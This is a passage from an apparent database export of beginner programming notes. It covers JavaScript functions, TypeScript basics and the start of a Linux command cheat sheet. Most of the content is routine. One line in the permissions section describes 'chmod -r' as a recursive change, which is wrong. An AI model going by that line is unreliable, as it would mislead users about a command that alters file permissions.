    "value": "// Regular function\nfunction regularFunc() {\n  console.log(this);\n}\nconst obj = { regularFunc };\nobj.regularFunc(); // `this` refers to `obj`\n\n// Arrow function\nconst arrowFunc = () => {\n  console.log(this);\n};\narrowFunc(); // `this` refers to the surrounding context (global object or undefined in strict mode)\n",
    "before_description": "<ul><li>In regular functions, this refers to the object that called the function.</li>\n<li>In arrow functions, this is lexically bound to the context in which the function was created (it does not create its own this).</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:19:08.200Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:19:08.200Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1788d9565b3898e302b8"
    },
    "type": "code",
    "asc_index": 10,
    "title": "8. Callback Functions",
    "value": "function fetchData(callback) {\n  setTimeout(() => {\n    callback('Data fetched');\n  }, 2000);\n}\n\nfetchData((message) => {\n  console.log(message); // Data fetched\n});",
    "before_description": "A callback is a function passed into another function as an argument to be executed later.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:19:20.778Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:19:20.778Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1799d9565b3898e302b9"
    },
    "type": "code",
    "asc_index": 11,
    "title": "9. Immediately Invoked Function Expression (IIFE)",
    "value": "(function() {\n  console.log('I am executed immediately!');\n})(); // I am executed immediately!",
    "before_description": "An IIFE is a function that runs as soon as it is defined.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:19:37.962Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:19:37.962Z"
    }
  },
  {
    "_id": {
      "$oid": "673a17a6d9565b3898e302ba"
    },
    "type": "code",
    "asc_index": 12,
    "title": "10. Closures",
    "value": "function outer() {\n  let count = 0;\n  return function inner() {\n    count++;\n    console.log(count);\n  };\n}\n\nconst counter = outer();\ncounter(); // 1\ncounter(); // 2\ncounter(); // 3",
    "before_description": "A closure is a function that \"remembers\" its lexical scope even when the function is executed outside that scope.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:19:50.888Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:19:50.888Z"
    }
  },
  {
    "_id": {
      "$oid": "673a17b6d9565b3898e302bb"
    },
    "type": "code",
    "asc_index": 13,
    "title": "11. Recursion",
    "value": "function factorial(n) {\n  if (n === 0) return 1;\n  return n * factorial(n - 1);\n}\n\nconsole.log(factorial(5)); // 120",
    "before_description": "A function that calls itself.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:20:06.438Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:20:06.438Z"
    }
  },
  {
    "_id": {
      "$oid": "673a17c4d9565b3898e302bc"
    },
    "type": "code",
    "asc_index": 14,
    "title": "12. Function Constructor",
    "value": "const sum = new Function('a', 'b', 'return a + b');\nconsole.log(sum(2, 3)); // 5\n",
    "before_description": "Functions can be created dynamically using the Function constructor.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:20:20.809Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:20:20.809Z"
    }
  },
  {
    "_id": {
      "$oid": "673a17eed9565b3898e302bd"
    },
    "type": "code",
    "asc_index": 15,
    "title": "13. call(), apply(), and bind() Methods",
    "value": "function greet() {\n  console.log(`Hello, ${this.name}`);\n}\nconst user = { name: 'Alice' };\ngreet.call(user); // Hello, Alice",
    "before_description": "<ul><li>call(): Invokes the function with a specified this context and arguments passed individually.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:21:02.323Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:21:02.323Z"
    }
  },
  {
    "_id": {
      "$oid": "673a180ed9565b3898e302be"
    },
    "type": "code",
    "asc_index": 16,
    "title": "",
    "value": "function greet(city, country) {\n  console.log(`Hello, ${this.name} from ${city}, ${country}`);\n}\ngreet.apply(user, ['Paris', 'France']); // Hello, Alice from Paris, France",
    "before_description": "<ul><li>apply(): Similar to call(), but arguments are passed as an array.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:21:34.620Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:21:34.620Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1824d9565b3898e302bf"
    },
    "type": "code",
    "asc_index": 17,
    "title": "",
    "value": "const greetAlice = greet.bind(user);\ngreetAlice('Paris', 'France'); // Hello, Alice from Paris, France",
    "before_description": "<ul><li>bind(): Returns a new function with the this value set to the provided value and allows partial function application.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:21:56.670Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:21:56.670Z"
    }
  },
  {
    "_id": {
      "$oid": "673a184cd9565b3898e302c0"
    },
    "type": "code",
    "asc_index": 18,
    "title": "14. Higher-Order Functions",
    "value": "function multiplyBy(factor) {\n  return function(num) {\n    return num * factor;\n  };\n}\n\nconst multiplyBy2 = multiplyBy(2);\nconsole.log(multiplyBy2(5)); // 10",
    "before_description": "A higher-order function is a function that either accepts a function as an argument or returns a function as its result.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:22:36.566Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:36:08.029Z"
    }
  },
  {
    "_id": {
      "$oid": "673a1870d9565b3898e302c1"
    },
    "type": "text",
    "asc_index": 19,
    "title": "15. Function Expression vs Declaration",
    "value": "<table><tr><th>Feature</th><th>Function Declaration</th><th>Function Expression</th></tr><tr><td>Hoisting</td> <td>Yes</td><td>No</td></tr><tr><td>Can be called before declaration</td><td>Yes</td><td>No</td></tr><tr><td>Syntax</td><td>function foo() {}</td><td>const foo = function() {}</td></tr></table>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:23:12.354Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:41:55.365Z"
    }
  },
  {
    "_id": {
      "$oid": "673a187bd9565b3898e302c2"
    },
    "type": "text",
    "asc_index": 20,
    "title": "16. Function vs Arrow Function: Key Differences",
    "value": "Feature\tRegular Function\tArrow Function\nSyntax\tfunction()\t() => {}\nthis Binding\tOwn this\tLexical this\nArguments object\tAvailable\tNot available",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:23:23.605Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:23:23.605Z"
    }
  },
  {
    "_id": {
      "$oid": "673a18a5d9565b3898e302c3"
    },
    "type": "text",
    "asc_index": 21,
    "title": "17. Summary of Common Function Use Cases",
    "value": "<ul><li>Function Declaration: Define functions that are used across multiple parts of the code.</li>\n<li>Function Expression: Used when you need to assign a function to a variable.</li>\n<li>Arrow Functions: Ideal for callbacks and when you need to inherit this from the outer scope.</li>\n<li>Closures: When you need a function to \"remember\" variables from an outer scope.</li>\n<li>IIFE: Use when you want to run a function immediately after it's defined.</li></ul>",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T16:24:05.751Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:24:05.751Z"
    }
  },
  {
    "_id": {
      "$oid": "673a18bad9565b3898e302c4"
    },
    "type": "text",
    "asc_index": 22,
    "title": "18. Final Words",
    "value": "JavaScript functions are extremely versatile and can be used in a wide variety of ways, from simple calculations to complex asynchronous operations. Understanding the different types of functions and their use cases will help you write more efficient and maintainable JavaScript code.",
    "before_description": "",
    "after_description": "Happy Codding ;)",
    "createdAt": {
      "$date": "2024-11-17T16:24:26.469Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T16:42:33.125Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2bbad9565b3898e302c5"
    },
    "type": "code",
    "asc_index": 0,
    "title": "1. TypeScript Basics",
    "value": "let num: number = 42;",
    "before_description": "1.1. Basic Types\n<ul><li>number: Represents all numbers (integers, floats).</li></ul>",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-17T17:45:30.900Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:45:30.900Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2bdfd9565b3898e302c6"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "let str: string = \"Hello, TypeScript!\";",
    "before_description": "<ul><li>string: Represents text.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:46:07.616Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:46:07.616Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2bf6d9565b3898e302c7"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "let isActive: boolean = true;",
    "before_description": "<ul><li>boolean: Represents a true or false value.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:46:30.580Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:46:30.580Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c07d9565b3898e302c8"
    },
    "type": "code",
    "asc_index": 3,
    "title": "",
    "value": "let value: any = 5;\nvalue = \"Now it's a string\";",
    "before_description": "<ul><li>any: Represents any value. Disables type checking.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:46:47.141Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:46:47.141Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c17d9565b3898e302c9"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "function logMessage(message: string): void {\n  console.log(message);\n}",
    "before_description": "<ul><li>void: Represents no value (used as the return type of functions).</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:47:03.877Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:47:03.877Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c2ad9565b3898e302ca"
    },
    "type": "code",
    "asc_index": 5,
    "title": "",
    "value": "let n: null = null;\nlet u: undefined = undefined;",
    "before_description": "<ul><li>null and undefined: Represent the absence of a value.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:47:22.131Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:47:22.131Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c58d9565b3898e302cb"
    },
    "type": "code",
    "asc_index": 6,
    "title": "",
    "value": "let numbers: number[] = [1, 2, 3, 4];",
    "before_description": "1.2. Arrays\n<ul><li>Array with fixed type:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:48:08.603Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:48:08.603Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c6ed9565b3898e302cc"
    },
    "type": "code",
    "asc_index": 7,
    "title": "",
    "value": "let strings: Array<string> = [\"apple\", \"banana\", \"cherry\"];",
    "before_description": "<ul><li>Array with generic type:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:48:30.913Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:48:30.913Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2c8ad9565b3898e302cd"
    },
    "type": "code",
    "asc_index": 8,
    "title": "",
    "value": "let tuple: [string, number, boolean] = [\"hello\", 10, true];",
    "before_description": "1.3. Tuples\nTuples allow arrays with mixed types and fixed length.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:48:58.632Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:48:58.632Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2ca6d9565b3898e302ce"
    },
    "type": "code",
    "asc_index": 9,
    "title": "",
    "value": "enum Direction {\n  Up = 1,\n  Down,\n  Left,\n  Right,\n}\n\nlet move: Direction = Direction.Up;",
    "before_description": "1.4. Enums\nEnums represent a set of named constants.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:49:26.693Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:49:26.693Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2cb6d9565b3898e302cf"
    },
    "type": "code",
    "asc_index": 10,
    "title": "",
    "value": "let person: { name: string; age: number } = { name: \"Alice\", age: 25 };",
    "before_description": "1.5. Object Types\nObject with specific shape:",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:49:42.428Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:49:42.428Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2cdbd9565b3898e302d0"
    },
    "type": "code",
    "asc_index": 11,
    "title": "2. Functions",
    "value": "function add(a: number, b: number): number {\n  return a + b;\n}",
    "before_description": "2.1. Function Types\n<ul><li>Function with parameters and return type:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:50:19.954Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:50:19.954Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2cf5d9565b3898e302d1"
    },
    "type": "code",
    "asc_index": 12,
    "title": "",
    "value": "function greet(name: string, age?: number): string {\n  return `Hello ${name}, you are ${age ? age : \"unknown\"}`;\n}\n",
    "before_description": "<ul><li>Function with optional parameters:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:50:45.799Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:50:45.799Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d07d9565b3898e302d2"
    },
    "type": "code",
    "asc_index": 13,
    "title": "",
    "value": "function multiply(a: number, b: number = 2): number {\n  return a * b;\n}",
    "before_description": "<ul><li>Default Parameters:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:51:03.683Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:51:03.683Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d16d9565b3898e302d3"
    },
    "type": "code",
    "asc_index": 14,
    "title": "",
    "value": "function sum(...nums: number[]): number {\n  return nums.reduce((total, num) => total + num, 0);\n}",
    "before_description": "<ul><li>Rest Parameters:</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:51:18.777Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:51:18.777Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d5dd9565b3898e302d4"
    },
    "type": "code",
    "asc_index": 15,
    "title": "3. Interfaces",
    "value": "interface Person {\n  name: string;\n  age: number;\n}\n\nlet user: Person = { name: \"Alice\", age: 30 };\n",
    "before_description": "3.1. Basic Interface",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:52:29.439Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:52:29.439Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d69d9565b3898e302d5"
    },
    "type": "code",
    "asc_index": 16,
    "title": "",
    "value": "interface Product {\n  id: number;\n  name: string;\n  description?: string; // Optional property\n}",
    "before_description": "3.2. Optional Properties",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:52:41.437Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:52:41.437Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d76d9565b3898e302d6"
    },
    "type": "code",
    "asc_index": 17,
    "title": "",
    "value": "interface Car {\n  readonly make: string;\n  model: string;\n}\n\nconst myCar: Car = { make: \"Toyota\", model: \"Corolla\" };\n// myCar.make = \"Honda\"; // Error: cannot assign to 'make' because it is a read-only property\n",
    "before_description": "3.3. Readonly Properties",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:52:54.652Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:52:54.652Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2d8ad9565b3898e302d7"
    },
    "type": "code",
    "asc_index": 18,
    "title": "4. Classes",
    "value": "class Person {\n  name: string;\n  age: number;\n\n  constructor(name: string, age: number) {\n    this.name = name;\n    this.age = age;\n  }\n\n  greet(): string {\n    return `Hello, my name is ${this.name}`;\n  }\n}\n\nconst person = new Person(\"Alice\", 30);\nconsole.log(person.greet()); // Hello, my name is Alice",
    "before_description": "4.1. Class Declaration",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:53:14.940Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:53:14.940Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2dbad9565b3898e302d8"
    },
    "type": "code",
    "asc_index": 19,
    "title": "",
    "value": "class Employee {\n  private id: number;\n  protected name: string;\n  \n  constructor(id: number, name: string) {\n    this.id = id;\n    this.name = name;\n  }\n  \n  getId(): number {\n    return this.id;\n  }\n}\n\nconst emp = new Employee(1, \"John\");\n// emp.id = 2; // Error: Property 'id' is private and only accessible within class 'Employee'\n",
    "before_description": "4.2. Access Modifiers\n<ul><li>public (default): Accessible from anywhere.</li>\n<li>private: Only accessible within the class.</li>\n<li>protected: Accessible within the class and subclasses.</li></ul>",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:54:02.923Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:54:02.923Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2dc7d9565b3898e302d9"
    },
    "type": "code",
    "asc_index": 20,
    "title": "",
    "value": "class Employee extends Person {\n  role: string;\n\n  constructor(name: string, age: number, role: string) {\n    super(name, age); // Call the parent class constructor\n    this.role = role;\n  }\n\n  greet(): string {\n    return `${super.greet()} and I work as a ${this.role}`;\n  }\n}\n\nconst emp = new Employee(\"Alice\", 30, \"Developer\");\nconsole.log(emp.greet()); // Hello, my name is Alice and I work as a Developer",
    "before_description": "4.3. Inheritance",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:54:15.091Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:54:15.091Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2dddd9565b3898e302da"
    },
    "type": "code",
    "asc_index": 21,
    "title": "5. Generics",
    "value": "function identity<T>(arg: T): T {\n  return arg;\n}\n\nlet output = identity(\"Hello\"); // T is inferred as string\nlet output2 = identity(100);    // T is inferred as number",
    "before_description": "Generics provide a way to work with any data type while maintaining the integrity of types.\n\n5.1. Generic Functions",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:54:37.118Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:54:37.118Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2de5d9565b3898e302db"
    },
    "type": "code",
    "asc_index": 22,
    "title": "",
    "value": "interface Box<T> {\n  value: T;\n}\n\nlet stringBox: Box<string> = { value: \"Hello\" };\nlet numberBox: Box<number> = { value: 42 };\n",
    "before_description": "5.2. Generic Interfaces",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:54:45.975Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:54:45.975Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2df8d9565b3898e302dc"
    },
    "type": "code",
    "asc_index": 23,
    "title": "6. Type Aliases",
    "value": "type Point = { x: number; y: number };\n\nlet pt: Point = { x: 10, y: 20 };",
    "before_description": "Type aliases allow you to create a new name for a type.\n\n6.1. Basic Type Alias",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:55:04.688Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:55:04.688Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e01d9565b3898e302dd"
    },
    "type": "code",
    "asc_index": 24,
    "title": "",
    "value": "type StringOrNumber = string | number;\n\nlet value: StringOrNumber = 42;\nvalue = \"Hello\"; // This is also valid",
    "before_description": "6.2. Union Types",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:55:13.304Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:55:13.304Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e26d9565b3898e302de"
    },
    "type": "code",
    "asc_index": 25,
    "title": "7. Type Assertions",
    "value": "let someValue: any = \"Hello, TypeScript!\";\nlet strLength: number = (someValue as string).length; // Type assertion",
    "before_description": "Type assertions allow you to override TypeScript’s inferred type.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:55:50.671Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:55:50.671Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e36d9565b3898e302df"
    },
    "type": "code",
    "asc_index": 26,
    "title": "8. Type Guards",
    "value": "function isString(value: any): value is string {\n  return typeof value === \"string\";\n}\n\nfunction example(value: string | number) {\n  if (isString(value)) {\n    console.log(value.length); // value is now narrowed to string\n  } else {\n    console.log(value.toFixed()); // value is now narrowed to number\n  }\n}",
    "before_description": "Type guards narrow down the type of a variable within a conditional block.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:56:06.756Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:56:06.756Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e4fd9565b3898e302e0"
    },
    "type": "code",
    "asc_index": 27,
    "title": "9. Modules and Imports",
    "value": "// file1.ts\nexport const greeting = \"Hello, world!\";\nexport function greet(name: string) {\n  return `Hello, ${name}`;\n}\n",
    "before_description": "9.1. Exporting Modules",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:56:31.920Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:56:31.920Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e58d9565b3898e302e1"
    },
    "type": "code",
    "asc_index": 28,
    "title": "",
    "value": "// file2.ts\nimport { greeting, greet } from './file1';\n\nconsole.log(greeting); // Hello, world!\nconsole.log(greet(\"Alice\")); // Hello, Alice",
    "before_description": "9.2. Importing Modules",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:56:40.128Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:56:40.128Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e69d9565b3898e302e2"
    },
    "type": "code",
    "asc_index": 29,
    "title": "10. Advanced Types",
    "value": "type Person = { name: string; age: number };\ntype Address = { city: string; country: string };\n\ntype PersonWithAddress = Person & Address;\n\nconst personWithAddress: PersonWithAddress = {\n  name: \"Alice\",\n  age: 30,\n  city: \"New York\",\n  country: \"USA\"\n};\n",
    "before_description": "10.1. Intersection Types\n\nCombines multiple types into one.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:56:57.951Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:56:57.951Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e75d9565b3898e302e3"
    },
    "type": "code",
    "asc_index": 30,
    "title": "",
    "value": "type IsString<T> = T extends string ? \"Yes\" : \"No\";\n\ntype Test1 = IsString<string>;  // \"Yes\"\ntype Test2 = IsString<number>;  // \"No\"\n",
    "before_description": "10.2. Conditional Types\n\nConditional types allow you to choose a type based on a condition.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:57:09.605Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:57:09.605Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e86d9565b3898e302e4"
    },
    "type": "code",
    "asc_index": 31,
    "title": "11. Type Inference",
    "value": "let num = 10; // TypeScript infers 'num' as number\nlet str = \"Hello\"; // TypeScript infers 'str' as string",
    "before_description": "TypeScript can automatically infer types when they are not explicitly defined.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-17T17:57:26.045Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:57:26.045Z"
    }
  },
  {
    "_id": {
      "$oid": "673a2e9fd9565b3898e302e5"
    },
    "type": "text",
    "asc_index": 32,
    "title": "12. Conclusion",
    "value": "TypeScript is a powerful, statically typed superset of JavaScript that adds type safety to your code, reducing runtime errors and improving maintainability. \nBy using TypeScript's features like type aliases, interfaces, generics, and type inference, you can create more robust and scalable applications.",
    "before_description": "",
    "after_description": "Happy Codding ;)",
    "createdAt": {
      "$date": "2024-11-17T17:57:51.565Z"
    },
    "updatedAt": {
      "$date": "2024-11-17T17:57:51.565Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe1ed9565b3898e302e6"
    },
    "type": "command",
    "asc_index": 0,
    "title": "1. File and Directory Operations",
    "value": "ls        # List files in the current directory\nls -l     # List files with details (permissions, size, etc.)\nls -a     # List all files, including hidden ones\nls -lh    # List files with human-readable sizes (e.g., KB, MB)",
    "before_description": "ls – List files and directories.",
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-18T04:10:06.550Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:10:06.550Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe2ad9565b3898e302e7"
    },
    "type": "command",
    "asc_index": 1,
    "title": "",
    "value": "cd /path/to/directory   # Change to specified directory\ncd ~                     # Change to home directory\ncd ..                    # Go up one directory level",
    "before_description": "cd – Change directory.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:10:18.844Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:10:18.844Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe38d9565b3898e302e8"
    },
    "type": "command",
    "asc_index": 2,
    "title": "",
    "value": "pwd      # Show the current directory path",
    "before_description": "pwd – Print working directory.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:10:32.399Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:10:32.399Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe44d9565b3898e302e9"
    },
    "type": "command",
    "asc_index": 3,
    "title": "",
    "value": "mkdir newdir   # Create a directory named 'newdir'\nmkdir -p /path/to/dir   # Create intermediate directories as needed",
    "before_description": "mkdir – Create a directory.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:10:44.296Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:10:44.296Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe52d9565b3898e302ea"
    },
    "type": "command",
    "asc_index": 4,
    "title": "",
    "value": "rmdir mydir  # Remove the empty directory 'mydir'",
    "before_description": "rmdir – Remove an empty directory.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:10:58.094Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:10:58.094Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe64d9565b3898e302eb"
    },
    "type": "command",
    "asc_index": 5,
    "title": "",
    "value": "rm file.txt           # Delete a file\nrm -r mydir           # Delete a directory and its contents\nrm -rf mydir          # Forcefully delete a directory (ignores warnings)",
    "before_description": "rm – Remove files or directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:11:16.943Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:11:16.943Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe72d9565b3898e302ec"
    },
    "type": "command",
    "asc_index": 6,
    "title": "",
    "value": "cp file1.txt file2.txt         # Copy file1.txt to file2.txt\ncp -r dir1/ dir2/              # Copy a directory and its contents",
    "before_description": "cp – Copy files and directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:11:30.844Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:11:30.844Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe7ad9565b3898e302ed"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "mv file1.txt file2.txt         # Rename file1.txt to file2.txt\nmv file.txt /path/to/dir/      # Move file.txt to another directory",
    "before_description": "mv – Move or rename files and directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:11:38.623Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:11:38.623Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe88d9565b3898e302ee"
    },
    "type": "command",
    "asc_index": 8,
    "title": "",
    "value": "find /path -name \"filename\"     # Find files by name\nfind /path -type f -name \"*.txt\" # Find all .txt files",
    "before_description": "find – Search for files and directories.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:11:52.510Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:11:52.510Z"
    }
  },
  {
    "_id": {
      "$oid": "673abe96d9565b3898e302ef"
    },
    "type": "command",
    "asc_index": 9,
    "title": "",
    "value": "locate filename       # Locate a file by name\nupdatedb              # Update the database for `locate` (needs root)",
    "before_description": "locate – Find files by name (faster than find if database is up-to-date).",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:12:06.769Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:12:06.769Z"
    }
  },
  {
    "_id": {
      "$oid": "673abea3d9565b3898e302f0"
    },
    "type": "command",
    "asc_index": 10,
    "title": "",
    "value": "touch file.txt    # Create an empty file or update file timestamp",
    "before_description": "touch – Create an empty file or update file timestamps.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:12:19.091Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:12:19.091Z"
    }
  },
  {
    "_id": {
      "$oid": "673abeb6d9565b3898e302f1"
    },
    "type": "command",
    "asc_index": 11,
    "title": "2. File Permissions",
    "value": "chmod 755 file.txt    # Set rwx for owner, rx for group and others\nchmod +x file.sh      # Make a file executable\nchmod -r 644 file.txt # Set permissions recursively",
    "before_description": "chmod – Change file permissions.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:12:38.433Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:12:38.433Z"
    }
  },
  {
    "_id": {
      "$oid": "673abec3d9565b3898e302f2"
    },
    "type": "code",
    "asc_index": 12,
    "title": "",
    "value": "chown user:group file.txt    # Change ownership to user and group\nchown -R user:group /path    # Recursively change ownership",
    "before_description": "chown – Change file ownership.",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-18T04:12:51.564Z"
    },
    "updatedAt": {
      "$date": "2024-11-18T04:12:51.564Z"
    }
  },
  {
    "_id": {
      "$oid": "673abed0d9565b3898e302f3"
    },
    "type": "command",
    "asc_index": 13,
    "title": "",
